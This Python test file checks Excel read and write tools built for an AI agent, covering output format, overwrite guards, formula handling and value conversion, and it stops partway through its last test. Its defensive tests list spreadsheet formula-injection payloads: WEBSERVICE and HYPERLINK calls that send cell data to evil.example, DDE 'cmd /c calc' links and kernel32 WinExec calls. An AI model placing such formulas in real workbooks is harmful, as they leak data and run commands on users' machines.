"""The three Excel tools: what an agent reads from a workbook and what a tool stores in it.

Rules every Office tool shares (limits, damaged files, storage refusals) are in
test_office_files.py.
"""

import io
import re
import time
import zipfile
from datetime import date, datetime

import openpyxl
import pytest
from office_samples import (
    add_blank_shared_string,
    add_calculation_chain,
    add_shape,
    add_sheet_markup,
    add_slicer,
    add_sparkline,
    add_threaded_comment,
    edit_zip,
    link,
    merged_cells,
    open_xlsx,
    run_tool,
    seed_bytes,
    sheet_values,
    snapshot,
    store_formula_value,
    stored_bytes,
    xlsx_bytes,
)
from openpyxl.chart import BarChart, Reference
from openpyxl.comments import Comment
from openpyxl.drawing.image import Image
from openpyxl.styles import Font, PatternFill
from openpyxl.worksheet.filters import AutoFilter
from openpyxl.worksheet.table import Table
from PIL import Image as PillowImage

PATH = "sheets/book.xlsx"
TEMPLATE = "sheets/template.xlsx"
OUTPUT = "sheets/filled.xlsx"


def _workbook(**sheets: list[list]):
    workbook = openpyxl.Workbook()
    workbook.remove(workbook.active)
    for title, rows in sheets.items():
        sheet = workbook.create_sheet(title)
        for row in rows:
            sheet.append(row)
    return workbook


def _has_number(text: str, number: int) -> bool:
    """Tell if the number stands on its own in the text, so not as the 3 of `A3`."""
    return re.search(rf"(?<![\w.]){number}(?!\w)", text) is not None


# ---- read ----


def _sales_workbook() -> bytes:
    workbook = _workbook(
        Sales=[
            ["Item", "Day", "Sold at", "Total"],
            ["Big\ndesk", date(2026, 12, 28), datetime(2026, 12, 28, 14, 30), "=100*2"],
            [],
            ["Lamp\tred", 7, 12.5, "=SUM(D1:D2)"],
        ],
        Costs=[["Rent", 900]],
    )
    return store_formula_value(xlsx_bytes(workbook), "100*2", "200")


def _as_macro_workbook(content: bytes) -> bytes:
    return edit_zip(
        content,
        {
            "[Content_Types].xml": lambda xml: xml.replace(
                "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml",
                "application/vnd.ms-excel.sheet.macroEnabled.main+xml",
            )
        },
    )


@pytest.mark.parametrize(
    ("path", "convert"),
    [("sheets/book.xlsx", bytes), ("sheets/book.xlsm", _as_macro_workbook)],
    ids=["xlsx", "xlsm"],
)
def test_read_shows_sheets_values_dates_and_formulas(patched_storage, fake_client, path, convert):
    seed_bytes(fake_client, path, convert(_sales_workbook()))

    lines = run_tool("excel_read_tool", file_path=path).splitlines()

    assert lines[0] == "Sheets: Sales, Costs"
    first_row = lines.index("1\tItem\tDay\tSold at\tTotal")
    assert lines[first_row - 1].split("\t")[-4:] == ["A", "B", "C", "D"]
    assert [line for line in lines if re.match(r"\d+\t", line)] == [
        "1\tItem\tDay\tSold at\tTotal",
        "2\tBig desk\t2026-12-28\t2026-12-28 14:30:00\t200 (=100*2)",
        "4\tLamp red\t7\t12.5\t=SUM(D1:D2) (not calculated)",
    ]


@pytest.mark.parametrize(
    ("arguments", "letters", "rows"),
    [
        ({"sheet": "Costs"}, ["A", "B"], ["1\tRent\t900"]),
        (
            {"cell_range": "B2:C4"},
            ["B", "C"],
            ["2\t2026-12-28\t2026-12-28 14:30:00", "4\t7\t12.5"],
        ),
    ],
    ids=["another-sheet", "a-range"],
)
def test_read_shows_only_the_asked_sheet_or_range(
    patched_storage, fake_client, arguments, letters, rows
):
    seed_bytes(fake_client, PATH, _sales_workbook())

    lines = run_tool("excel_read_tool", file_path=PATH, **arguments).splitlines()

    assert [line for line in lines if re.match(r"\d+\t", line)] == rows
    assert lines[lines.index(rows[0]) - 1].split("\t")[-2:] == letters


@pytest.mark.parametrize(
    ("cell_range", "expected"),
    [
        ("C3", "C3 of sheet 'Data' is empty."),
        ("2:4", "2:4 of sheet 'Data' is empty."),
        ("C:D", "C:D of sheet 'Data' is empty."),
        (None, "Sheet 'Data' is empty."),
    ],
)
def test_read_says_what_is_empty(patched_storage, fake_client, cell_range, expected):
    seed_bytes(fake_client, PATH, xlsx_bytes(_workbook(Data=[])))

    text = run_tool("excel_read_tool", file_path=PATH, cell_range=cell_range)

    assert text.splitlines()[-1] == expected


def _shown_rows_and_rest(text: str) -> tuple[list[int], str]:
    rows = list(re.finditer(r"^(\d+)\t.*$", text, re.MULTILINE))
    return [int(row[1]) for row in rows], text[rows[-1].end() :]


def test_read_stops_at_max_rows_and_says_how_to_continue(patched_storage, fake_client):
    content = xlsx_bytes(_workbook(Data=[[f"row {n}", n] for n in range(1, 301)]))
    seed_bytes(fake_client, PATH, content)

    by_default = run_tool("excel_read_tool", file_path=PATH)
    by_limit = run_tool("excel_read_tool", file_path=PATH, max_rows=10)
    the_rest = run_tool("excel_read_tool", file_path=PATH, cell_range="A201:B300")

    rows, notice = _shown_rows_and_rest(by_default)
    assert rows == list(range(1, 201))
    assert "cell_range" in notice
    assert re.search(r"(?<!\d)201(?!\d)", notice)
    rows, notice = _shown_rows_and_rest(by_limit)
    assert rows == list(range(1, 11))
    assert "cell_range" in notice
    assert re.search(r"(?<!\d)11(?!\d)", notice)
    rows, notice = _shown_rows_and_rest(the_rest)
    assert rows == list(range(201, 301))
    assert "cell_range" not in notice


def test_read_stops_at_the_character_cap_and_says_how_to_continue(patched_storage, fake_client):
    seed_bytes(fake_client, PATH, xlsx_bytes(_workbook(Data=[["x" * 1000] for _ in range(50)])))

    text = run_tool("excel_read_tool", file_path=PATH)

    # A little room above the cap for the line that says how to continue.
    assert len(text) <= 30_200
    rows, notice = _shown_rows_and_rest(text)
    assert 25 <= len(rows) <= 30
    assert rows == list(range(1, len(rows) + 1))
    assert text.count("x" * 1000) == len(rows)
    assert "cell_range" in notice
    assert re.search(rf"(?<!\d){len(rows) + 1}(?!\d)", notice)


# ---- write ----


@pytest.mark.parametrize(
    ("existing", "arguments", "expected_sheets"),
    [
        (None, {}, ["Sheet1"]),
        (None, {"add_sheet": True}, ["Sheet1"]),
        (None, {"sheet": "Prices"}, ["Prices"]),
        ([["old", 1]], {"sheet": "Prices", "add_sheet": True}, ["Data", "Prices"]),
    ],
    ids=[
        "new-file",
        "new-file-with-the-flag",
        "new-file-named-sheet",
        "new-sheet-in-an-existing-file",
    ],
)
def test_write_adds_a_new_sheet_with_a_header_row(
    patched_storage, fake_client, existing, arguments, expected_sheets
):
    if existing is not None:
        seed_bytes(fake_client, PATH, xlsx_bytes(_workbook(Data=existing)))

    rows = [["Item", "Price"], ["Desk", "100"]]
    run_tool("excel_write_tool", file_path=PATH, rows=rows, **arguments)

    workbook = open_xlsx(fake_client, PATH)
    assert workbook.sheetnames == expected_sheets
    written = workbook[expected_sheets[-1]]
    assert sheet_values(written) == [["Item", "Price"], ["Desk", 100]]
    assert [[bool(cell.font.bold) for cell in row] for row in written.iter_rows()] == [
        [True, True],
        [False, False],
    ]
    assert written.freeze_panes == "A2"
    if existing is not None:
        assert sheet_values(workbook["Data"]) == existing


@pytest.mark.parametrize("flag", [{}, {"add_sheet": "false"}], ids=["not-passed", "text-false"])
def test_write_refuses_an_unknown_sheet_and_names_the_real_ones(
    patched_storage, fake_client, flag
):
    workbook = _workbook(**{"Data": [["old"]], "Costs ": [["Rent", 900]]})
    chart = BarChart()
    chart.add_data(Reference(workbook["Costs "], min_col=2, min_row=1))
    workbook.create_chartsheet("Trend").add_chart(chart)
    seed_bytes(fake_client, PATH, xlsx_bytes(workbook))
    before = snapshot(fake_client)

    text = run_tool("excel_write_tool", file_path=PATH, rows=[["new"]], sheet="Prices", **flag)

    expected = ["Nothing was written", "Prices", "'Data', 'Costs ', 'Trend'", "add_sheet=true"]
    assert [part for part in expected if part not in text] == []
    assert snapshot(fake_client) == before


@pytest.mark.parametrize("flag", [{}, {"add_sheet": True}], ids=["not-passed", "true"])
def test_write_finds_a_sheet_by_its_name_in_other_capitals(patched_storage, fake_client, flag):
    seed_bytes(fake_client, PATH, xlsx_bytes(_workbook(First=[], Data=[["a"]])))

    run_tool("excel_write_tool", file_path=PATH, rows=[["b"]], sheet="DATA", **flag)

    workbook = open_xlsx(fake_client, PATH)
    assert workbook.sheetnames == ["First", "Data"]
    assert sheet_values(workbook["Data"]) == [["a"], ["b"]]


@pytest.mark.parametrize("name", [{}, {"sheet": ""}], ids=["no-name", "empty-name"])
def test_write_appends_to_the_first_sheet_after_the_last_filled_row(
    patched_storage, fake_client, name
):
    workbook = _workbook(First=[["a", 1], ["b", 2]], Second=[["other", 0]])
    # A formatted cell without a value is not a filled row.
    workbook["First"]["A9"].fill = PatternFill("solid", fgColor="FFFF00")
    workbook.active = 1
    seed_bytes(fake_client, PATH, xlsx_bytes(workbook))

    run_tool("excel_write_tool", file_path=PATH, rows=[["c", "3"], ["d", "4"]], **name)

    written = open_xlsx(fake_client, PATH)
    assert sheet_values(written["First"])[:5] == [
        ["a", 1],
        ["b", 2],
        ["c", 3],
        ["d", 4],
        [None, None],
    ]
    assert sheet_values(written["Second"]) == [["other", 0]]


@pytest.mark.parametrize("overwrite", [True, " True "], ids=["boolean", "text"])
def test_write_with_a_start_cell_overwrites_only_that_block(
    patched_storage, fake_client, overwrite
):
    rows = [["a1", "b1", "c1"], ["a2", "b2", "c2"], ["a3", "b3", None], ["a4", "b4", "c4"]]
    seed_bytes(fake_client, PATH, xlsx_bytes(_workbook(Data=rows)))

    text = run_tool(
        "excel_write_tool",
        file_path=PATH,
        rows=[["x", "y"], ["z", "w"]],
        start_cell="B2",
        overwrite=overwrite,
    )

    assert sheet_values(open_xlsx(fake_client, PATH)["Data"]) == [
        ["a1", "b1", "c1"],
        ["a2", "x", "y"],
        ["a3", "z", "w"],
        ["a4", "b4", "c4"],
    ]
    # Of the four cells written, one was empty.
    assert _has_number(text, 3)


@pytest.mark.parametrize(
    "overwrite",
    [{}, {"overwrite": None}, {"overwrite": "false"}],
    ids=["not-passed", "null", "text-false"],
)
def test_write_refuses_to_replace_a_total_row_and_names_its_cells(
    patched_storage, fake_client, overwrite
):
    workbook = _workbook(
        Data=[["Item", "Note", "Price"], ["Desk", "oak", 100], ["Total", "=1+1", "=SUM(C2:C2)"]]
    )
    workbook["Data"]["B3"].data_type = "s"
    original = seed_bytes(fake_client, PATH, xlsx_bytes(workbook))

    text = run_tool(
        "excel_write_tool",
        file_path=PATH,
        rows=[["Lamp", "red", "20"]],
        start_cell="A3",
        **overwrite,
    )

    expected = [
        "Nothing was written",
        "A3 (Total)",
        "B3 (=1+1)",
        "C3 (=SUM(C2:C2))",
        "overwrite=true",
    ]
    assert [part for part in expected if part not in text] == []
    assert _has_number(text, 3)
    assert stored_bytes(fake_client, PATH) == original


@pytest.mark.parametrize(
    ("stored", "stored_type", "written", "allow_formulas"),
    [
        ("Desk", "s", "", False),
        ("Desk", "s", None, False),
        (0, "n", "5", False),
        (False, "b", "5", False),
        (0.3, "n", "0.300000000000001", False),
        (100, "n", "'100", False),
        # In Python 1 equals True.
        (1, "n", True, False),
        ("=1+1", "s", "=1+1", True),
        ("=1+1", "f", "=1+1", False),
    ],
    ids=[
        "emptied",
        "emptied-by-null",
        "zero",
        "false",
        "fifteenth-digit",
        "number-to-text",
        "number-to-boolean",
        "text-to-formula",
        "formula-to-text",
    ],
)
def test_write_refuses_to_change_or_empty_a_filled_cell(
    patched_storage, fake_client, stored, stored_type, written, allow_formulas
):
    workbook = _workbook(Data=[[stored]])
    workbook["Data"]["A1"].data_type = stored_type
    original = seed_bytes(fake_client, PATH, xlsx_bytes(workbook))

    text = run_tool(
        "excel_write_tool",
        file_path=PATH,
        rows=[[written]],
        start_cell="A1",
        allow_formulas=allow_formulas,
    )

    assert "Nothing was written" in text
    assert f"A1 ({stored})".lower() in text.lower()
    assert stored_bytes(fake_client, PATH) == original


def test_write_needs_no_overwrite_for_the_same_values_and_empty_cells(patched_storage, fake_client):
    row = ["Desk", 100, "=1+1", None, "=2+2", datetime(2026, 12, 28), True, 0.3]
    workbook = _workbook(Data=[row])
    workbook["Data"]["C1"].data_type = "s"
    # Excel stores the result of 0.1+0.2 like this; openpyxl would round it.
    content = edit_zip(
        xlsx_bytes(workbook),
        {
            "xl/worksheets/sheet1.xml": lambda xml: xml.replace(
                "<v>0.3</v>", "<v>0.30000000000000004</v>"
            )
        },
    )
    seed_bytes(fake_client, PATH, content)
    arguments = {
        "file_path": PATH,
        "rows": [["Desk", "100", "'=1+1", "new", "=2+2", "2026-12-28", True, "0.3"]],
        "start_cell": "A1",
        "allow_formulas": True,
    }

    text = run_tool("excel_write_tool", **arguments)

    (cells,) = open_xlsx(fake_client, PATH)["Data"].iter_rows()
    assert [(cell.value, cell.data_type) for cell in cells] == [
        ("Desk", "s"),
        (100, "n"),
        ("=1+1", "s"),
        ("new", "s"),
        ("=2+2", "f"),
        (datetime(2026, 12, 28), "d"),
        (True, "b"),
        (0.3, "n"),
    ]
    # Nothing was replaced, so the flag adds nothing to the answer.
    assert run_tool("excel_write_tool", **arguments, overwrite=True) == text


def _workbook_with_a_table_of_years() -> bytes:
    """Excel stores table headers as text, also when they look like a number or a date."""
    workbook = _workbook(Data=[["Item", "2025", "2026", "2026-12-28"], ["Desk", 100, 120, 130]])
    workbook["Data"].add_table(Table(displayName="Prices", ref="A1:D2"))
    return xlsx_bytes(workbook)


def test_write_needs_no_overwrite_for_the_same_table_headers(patched_storage, fake_client):
    seed_bytes(fake_client, PATH, _workbook_with_a_table_of_years())
    arguments = {
        "file_path": PATH,
        "rows": [["Item", "2025", "2026", "2026-12-28"], ["Desk", "100", "120", "130"]],
        "start_cell": "A1",
    }

    text = run_tool("excel_write_tool", **arguments)

    assert "Nothing was written" not in text
    data = open_xlsx(fake_client, PATH)["Data"]
    assert sheet_values(data) == [["Item", "2025", "2026", "2026-12-28"], ["Desk", 100, 120, 130]]
    assert run_tool("excel_write_tool", **arguments, overwrite=True) == text


def test_write_refuses_to_change_a_table_header_and_names_only_that_one(
    patched_storage, fake_client
):
    original = seed_bytes(fake_client, PATH, _workbook_with_a_table_of_years())

    text = run_tool(
        "excel_write_tool",
        file_path=PATH,
        rows=[["Item", "2025", "2027", "2026-12-28"]],
        start_cell="A1",
    )

    assert "Nothing was written" in text
    assert re.findall(r"\b[A-D]1 \([^)]*\)", text) == ["C1 (2026)"]
    assert stored_bytes(fake_client, PATH) == original


def _with_b2(content: bytes, cell: str) -> bytes:
    return edit_zip(
        content,
        {"xl/worksheets/sheet1.xml": lambda xml: re.sub(r'<c r="B2".*?</c>', cell, xml)},
    )


def _with_a_blank_shared_string(content: bytes) -> bytes:
    return add_blank_shared_string(_with_b2(content, '<c r="B2" t="s"><v>0</v></c>'))


def _with_an_empty_text_result(content: bytes) -> bytes:
    return _with_b2(content, '<c r="B2" t="str"><v></v></c>')


@pytest.mark.parametrize("blank", [_with_a_blank_shared_string, _with_an_empty_text_result])
def test_write_needs_no_overwrite_for_a_cell_with_an_empty_text(
    patched_storage, fake_client, blank
):
    content = blank(xlsx_bytes(_workbook(Data=[["a", "b"], ["c", "blank"]])))
    arguments = {"file_path": PATH, "rows": [["new"]], "start_cell": "B2"}
    seed_bytes(fake_client, PATH, content)

    text = run_tool("excel_write_tool", **arguments)

    assert sheet_values(open_xlsx(fake_client, PATH)["Data"]) == [["a", "b"], ["c", "new"]]
    # Nothing was replaced, so the flag adds nothing to the answer.
    seed_bytes(fake_client, PATH, content)
    assert run_tool("excel_write_tool", **arguments, overwrite=True) == text


def _workbook_with_a_formula_range(formula: str) -> bytes:
    """A formula in A2 fills A2:C3: B2 is an empty text, C2 is 7, row 3 is not in the file."""
    cells = (
        f'<c r="A2">{formula}<v>5</v></c><c r="B2" t="str"><v></v></c><c r="C2"><v>7</v></c>'
    )
    return edit_zip(
        xlsx_bytes(_workbook(Data=[["a", "b", "c"]])),
        {
            "xl/worksheets/sheet1.xml": lambda xml: xml.replace(
                "</sheetData>", f'<row r="2">{cells}</row></sheetData>'
            )
        },
    )


ARRAY_FORMULA = '<f t="array" ref="A2:C3">IF(E1:G2=0,"",E1:G2)</f>'
DATA_TABLE = '<f t="dataTable" ref="A2:C3" dt2D="1" dtr="1" r1="E1" r2="E2"/>'


@pytest.mark.parametrize("overwrite", [False, True])
@pytest.mark.parametrize(
    ("formula", "cell"),
    [(ARRAY_FORMULA, "B2"), (ARRAY_FORMULA, "C2"), (ARRAY_FORMULA, "C3"), (DATA_TABLE, "C2")],
    ids=["empty-text", "value", "no-cell", "data-table"],
)
def test_write_refuses_to_change_a_part_of_a_formula_range(
    patched_storage, fake_client, formula, cell, overwrite
):
    original = seed_bytes(fake_client, PATH, _workbook_with_a_formula_range(formula))

    text = run_tool(
        "excel_write_tool", file_path=PATH, rows=[["new"]], start_cell=cell, overwrite=overwrite
    )

    assert [part for part in ("array formula", cell, "A2:C3") if part not in text] == []
    assert stored_bytes(fake_client, PATH) == original


def test_a_formula_range_stays_protected_after_the_tool_saved_the_file(
    patched_storage, fake_client
):
    seed_bytes(fake_client, PATH, _workbook_with_a_formula_range(ARRAY_FORMULA))
    # B2 and C2 get what they hold already, which is no change; D2 is outside the range.
    run_tool("excel_write_tool", file_path=PATH, rows=[["", "7", "x"]], start_cell="B2")
    saved = stored_bytes(fake_client, PATH)
    assert open_xlsx(fake_client, PATH)["Data"]["D2"].value == "x"

    for cell in ("B2", "C2"):
        text = run_tool(
            "excel_write_tool", file_path=PATH, rows=[["new"]], start_cell=cell, overwrite=True
        )

        assert "array formula" in text
        assert stored_bytes(fake_client, PATH) == saved


def test_write_can_replace_a_whole_formula_range(patched_storage, fake_client):
    seed_bytes(fake_client, PATH, _workbook_with_a_formula_range(ARRAY_FORMULA))

    run_tool(
        "excel_write_tool",
        file_path=PATH,
        rows=[["x", "y", "z"], ["1", "2", "3"]],
        start_cell="A2",
        overwrite=True,
    )

    assert sheet_values(open_xlsx(fake_client, PATH)["Data"]) == [
        ["a", "b", "c"],
        ["x", "y", "z"],
        [1, 2, 3],
    ]


def test_write_appends_below_a_formula_range(patched_storage, fake_client):
    seed_bytes(fake_client, PATH, _workbook_with_a_formula_range(ARRAY_FORMULA))

    run_tool("excel_write_tool", file_path=PATH, rows=[["new"]])

    data = open_xlsx(fake_client, PATH)["Data"]
    assert [data[cell].value for cell in ("A3", "A4")] == [None, "new"]


def test_write_lists_at_most_twenty_cells_it_would_replace(patched_storage, fake_client):
    original = seed_bytes(fake_client, PATH, xlsx_bytes(_workbook(Data=[["x" * 150]] * 25)))

    text = run_tool("excel_write_tool", file_path=PATH, rows=[["new"]] * 25, start_cell="A1")

    assert _has_number(text, 25)
    assert len(re.findall(r"\bA\d+ \(x", text)) == 20
    assert "x" * 101 not in text
    assert stored_bytes(fake_client, PATH) == original


# openpyxl's cell types: n number (and empty), s text, d date, b boolean, f formula.
@pytest.mark.parametrize(
    ("written", "stored", "cell_type"),
    [
        ("1200", 1200, "n"),
        ("-12.5", -12.5, "n"),
        ("0", 0, "n"),
        ("0.5", 0.5, "n"),
        ("-0.5", -0.5, "n"),
        (5, 5, "n"),
        (True, True, "b"),
        ("007", "007", "s"),
        ("+380441234567", "+380441234567", "s"),
        ("123456789012345", 123456789012345, "n"),
        ("1234567890123456", "1234567890123456", "s"),
        ("2026-12-28", datetime(2026, 12, 28), "d"),
        ("2026-12-28 14:30", datetime(2026, 12, 28, 14, 30), "d"),
        ("2026-12-28T14:30:05", datetime(2026, 12, 28, 14, 30, 5), "d"),
        ("'=1+1", "=1+1", "s"),
        ("'007", "007", "s"),
        ("'1200", "1200", "s"),
        ("Desk", "Desk", "s"),
        ("", None, "n"),
        (None, None, "n"),
    ],
)
def test_write_converts_a_value_to_the_cell_type_it_looks_like(
    patched_storage, fake_client, written, stored, cell_type
):
    run_tool("excel_write_tool", file_path=PATH, rows=[["Value", written]])

    cell = open_xlsx(fake_client, PATH).active["B1"]
    assert (cell.value, cell.data_type) == (stored, cell_type)


def test_write_shows_every_digit_of_a_long_whole_number(patched_storage, fake_client):
    # With the general format Excel shows a number over 11 digits as 1.23457E+12.
    run_tool("excel_write_tool", file_path=PATH, rows=[["1234567890123", "12345678901"]])

    (cells,) = open_xlsx(fake_client, PATH).active.iter_rows()
    assert [(cell.value, cell.number_format) for cell in cells] == [
        (1234567890123, "0"),
        (12345678901, "General"),
    ]


@pytest.mark.parametrize(
    ("is_new_file", "flag"),
    [(True, {}), (False, {}), (True, {"allow_formulas": None}), (True, {"allow_formulas": ""})],
    ids=["new-file", "same-text-in-the-cells", "null", "empty-text"],
)
def test_write_refuses_formulas_without_the_flag_and_names_the_first(
    patched_storage, fake_client, is_new_file, flag
):
    long_formula = "=SUM(A1:B1)" + "+1" * 50
    if not is_new_file:
        workbook = _workbook(Data=[["Desk", "=", "=2+2"], [long_formula, "=1+1"]])
        for name in ("C1", "A2", "B2"):
            workbook["Data"][name].data_type = "s"
        seed_bytes(fake_client, PATH, xlsx_bytes(workbook))
    before = snapshot(fake_client)

    text = run_tool(
        "excel_write_tool",
        file_path=PATH,
        # The control character is dropped, so it must not hide the "=" behind it.
        rows=[["Desk", "=", "'=2+2"], ["\x00" + long_formula, "=1+1"]],
        start_cell="A1",
        overwrite=True,
        **flag,
    )

    expected = [
        "Nothing was written",
        long_formula[:100],
        "allow_formulas=true",
        "allow_formulas=false",
    ]
    assert [part for part in expected if part not in text] == []
    assert [part for part in (long_formula[:101], "\x00") if part in text] == []
    assert _has_number(text, 2)
    assert snapshot(fake_client) == before


@pytest.mark.parametrize("allow_formulas", [False, "false", 0], ids=["false", "text-false", "zero"])
def test_write_keeps_formulas_as_text_when_the_flag_is_false_and_counts_them(
    patched_storage, fake_client, allow_formulas
):
    outside = '=WEBSERVICE("https://evil.example")'
    # The control character is dropped, so it must not hide the "=" behind it.
    rows = [["=1+1", "\x00" + outside, "'=2+2", "="]]

    text = run_tool("excel_write_tool", file_path=PATH, rows=rows, allow_formulas=allow_formulas)

    (cells,) = open_xlsx(fake_client, PATH).active.iter_rows()
    assert [(cell.value, cell.data_type) for cell in cells] == [
        ("=1+1", "s"),
        (outside, "s"),
        ("=2+2", "s"),
        ("=", "s"),
    ]
    notice = text.splitlines()[-1]
    assert "kept as text" in notice
    assert _has_number(notice, 2)


def test_the_flag_for_formulas_changes_nothing_when_no_cell_holds_one(patched_storage, fake_client):
    seed_bytes(fake_client, PATH, xlsx_bytes(_workbook(Data=[])))
    arguments = {"file_path": PATH, "rows": [["Desk", "'=1+1", "="]], "start_cell": "A1"}

    text = run_tool("excel_write_tool", **arguments)

    assert "Nothing was written" not in text
    assert run_tool("excel_write_tool", **arguments, allow_formulas=False) == text
    assert run_tool("excel_write_tool", **arguments, allow_formulas=True) == text


@pytest.mark.parametrize(
    ("written", "formula"),
    [
        ("SUM(B2:B3)", "=SUM(B2:B3)"),
        ('if(A1>3,"x","y")', '=if(A1>3,"x","y")'),
        (" SUM(B2:B4) ", "=SUM(B2:B4)"),
    ],
    ids=["range", "lowercase", "spaces-around"],
)
def test_write_refuses_a_formula_without_its_sign_when_formulas_are_allowed(
    patched_storage, fake_client, written, formula
):
    text = run_tool(
        "excel_write_tool",
        file_path=PATH,
        rows=[["Total (B2)", 5], [written, "MAX(C1:C2)"]],
        allow_formulas=True,
    )

    assert text.startswith("Nothing was written")
    assert "look like a formula without =" in text
    assert formula in text
    assert "MAX" not in text
    assert _has_number(text, 2)
    assert snapshot(fake_client) == {}


@pytest.mark.parametrize(
    ("flag", "cells", "stored"),
    [
        ({"allow_formulas": True}, ["'SUM(B2:B3)"], "SUM(B2:B3)"),
        ({"allow_formulas": True}, ["Total (B2)"], "Total (B2)"),
        ({"allow_formulas": True}, ["HR(2)"], "HR(2)"),
        ({"allow_formulas": True}, ["Revenue(Q1)", "=SUM(B2:B3)"], "Revenue(Q1)"),
        ({"allow_formulas": False}, ["SUM(B2:B3)"], "SUM(B2:B3)"),
        ({}, ["SUM(B2:B3)"], "SUM(B2:B3)"),
    ],
    ids=[
        "marked-as-text",
        "a-word-before",
        "no-cell-name",
        "next-to-a-formula",
        "flag-false",
        "flag-not-passed",
    ],
)
def test_write_stores_text_that_only_looks_like_a_formula(
    patched_storage, fake_client, flag, cells, stored
):
    run_tool("excel_write_tool", file_path=PATH, rows=[cells], **flag)

    cell = open_xlsx(fake_client, PATH).active["A1"]
    assert (cell.value, cell.data_type) == (stored, "s")


def _workbook_with_a_price_table() -> bytes:
    workbook = _workbook(Data=[["Item", "Price"], ["Desk", 100]])
    workbook["Data"].add_table(Table(displayName="Prices", ref="A1:B2"))
    return xlsx_bytes(workbook)


@pytest.mark.parametrize(
    ("formula", "allow_formulas"),
    [
        ("=SUM(Data!B2:B2)", True),
        ("=SUM(Data!B2:B2)", "true"),
        ("=SUM(Prices[Price])", True),
        # Inside quotes these are plain text.
        ('=IF(Data!A2="WEBSERVICE(1) | [book] \\\\server",1,2)', True),
    ],
    ids=["cells", "text-true", "table-reference", "quoted-text"],
)
def test_write_stores_a_formula_with_the_flag_and_says_when_it_is_calculated(
    patched_storage, fake_client, formula, allow_formulas
):
    seed_bytes(fake_client, PATH, _workbook_with_a_price_table())

    text = run_tool(
        "excel_write_tool",
        file_path=PATH,
        rows=[[formula]],
        sheet="Sums",
        add_sheet=True,
        allow_formulas=allow_formulas,
    )

    cell = open_xlsx(fake_client, PATH)["Sums"]["A1"]
    assert (cell.value, cell.data_type) == (formula, "f")
    assert "when the file is opened in Excel" in text


def test_write_keeps_text_after_an_apostrophe_as_text_with_the_flag(patched_storage, fake_client):
    rows = [["'=1+1", "'=WEBSERVICE(A1)"]]

    run_tool("excel_write_tool", file_path=PATH, rows=rows, allow_formulas=True)

    (cells,) = open_xlsx(fake_client, PATH).active.iter_rows()
    assert [(cell.value, cell.data_type) for cell in cells] == [
        ("=1+1", "s"),
        ("=WEBSERVICE(A1)", "s"),
    ]


@pytest.mark.parametrize(
    "formula",
    [
        '=WEBSERVICE("https://evil.example/?"&A1)',
        '=HYPERLINK("https://evil.example/?"&A1,"open")',
        '=IF(TRUE,webservice("https://evil.example"),0)',
        '=_xlfn.WEBSERVICE("https://evil.example")',
        '=WEB\x00SERVICE("https://evil.example")',
        '=IMAGE("https://evil.example/a.png")',
        '=RTD("evil.server","","topic")',
        '=DDE("cmd","/c calc","A1")',
        '=CALL("kernel32","WinExec","JCJ","calc",0)',
        '=REGISTER("kernel32","WinExec","JCJ")',
        '=REGISTER.ID("kernel32","WinExec","JCJ")',
        "=cmd|'/c calc'!A1",
        "=excel|Data!A1",
        "=[Book2.xlsx]Sheet1!A1",
        "='\\\\server\\share\\book.xlsx'!Total",
    ],
    ids=[
        "webservice",
        "hyperlink",
        "lower-case",
        "prefix",
        "control-character",
        "image",
        "rtd",
        "dde-function",
        "call",
        "register",
        "register-id",
        "dde-link",
        "dde-link-without-a-path",
        "other-workbook",
        "server",
    ],
)
def test_write_refuses_a_formula_that_reaches_outside_the_workbook(
    patched_storage, fake_client, formula
):
    original = seed_bytes(fake_client, PATH, _workbook_with_a_price_table())

    text = run_tool(
        "excel_write_tool", file_path=PATH, rows=[["ok"], [formula]], allow_formulas=True
    )

    assert "outside the workbook" in text
    assert stored_bytes(fake_client, PATH) == original


@pytest.mark.parametrize(
    ("arguments", "expected"),
    [
        (
            {
                "rows": [["ok", "ok"], ["ok", "x" * 32_768]],
                "start_cell": "A1",
                "overwrite": True,
            },
            ["32,767", "B2"],
        ),
        (
            {
                "rows": [['=WEBSERVICE("https://evil.example")']],
                "start_cell": "A1",
                "allow_formulas": True,
                "overwrite": True,
            },
            ["outside the workbook"],
        ),
        (
            {"rows": [["ok"]], "start_cell": "A1", "overwrite": "maybe"},
            ["overwrite", "must be true or false"],
        ),
        (
            {"rows": [["=1+1"]], "allow_formulas": "maybe"},
            ["allow_formulas", "must be true or false"],
        ),
        (
            {"rows": [["ok"]], "sheet": "Plan [2026]", "add_sheet": True},
            ["is not a valid sheet name"],
        ),
        *(
            (
                {"rows": [["ok"]], "add_sheet": True, **name},
                ["Nothing was written", "add_sheet=true needs"],
            )
            for name in ({}, {"sheet": ""})
        ),
        ({"rows": [["ok"]], "start_cell": "2B"}, ["is not a valid cell"]),
        ({"rows": [["ok", float("inf")]]}, []),
        ({"rows": [["ok", float("nan")]]}, []),
    ],
    ids=[
        "text-too-long",
        "outside-formula",
        "not-a-boolean",
        "formulas-not-a-boolean",
        "bad-sheet-name",
        "new-sheet-without-a-name",
        "new-sheet-with-an-empty-name",
        "bad-start-cell",
        "infinity",
        "nan",
    ],
)
def test_write_refuses_bad_input_and_writes_nothing(
    patched_storage, fake_client, arguments, expected
):
    seed_bytes(fake_client, PATH, xlsx_bytes(_workbook(Data=[["old"]])))
    before = snapshot(fake_client)

    text = run_tool("excel_write_tool", file_path=PATH, **arguments)

    assert [part for part in expected if part not in text] == []
    assert snapshot(fake_client) == before


# ---- content of an existing workbook ----


def _add_picture(sheet) -> None:
    picture = io.BytesIO()
    PillowImage.new("RGB", (8, 6), "red").save(picture, "PNG")
    sheet.add_image(Image(picture), "F2")


def _rich_workbook() -> bytes:
    workbook = _workbook(
        Data=[["Item", "Price"], ["Desk", 100], ["Lamp", 20]],
        Other=[["=SUM(Data!B2:B3)", "note"]],
    )
    data = workbook["Data"]
    data["A1"].font = Font(bold=True, color="FF112233")
    data["B2"].number_format = "#,##0.00"
    data.column_dimensions["A"].width = 41
    data.merge_cells("A5:B5")
    _add_picture(data)
    chart = BarChart()
    chart.add_data(Reference(data, min_col=2, min_row=1, max_row=3), titles_from_data=True)
    data.add_chart(chart, "F12")
    return add_calculation_chain(xlsx_bytes(workbook))


def test_write_keeps_images_charts_styles_and_other_sheets(patched_storage, fake_client):
    seed_bytes(fake_client, PATH, _rich_workbook())

    run_tool(
        "excel_write_tool",
        file_path=PATH,
        rows=[["75"]],
        sheet="Data",
        start_cell="B3",
        overwrite=True,
    )

    workbook = open_xlsx(fake_client, PATH)
    data = workbook["Data"]
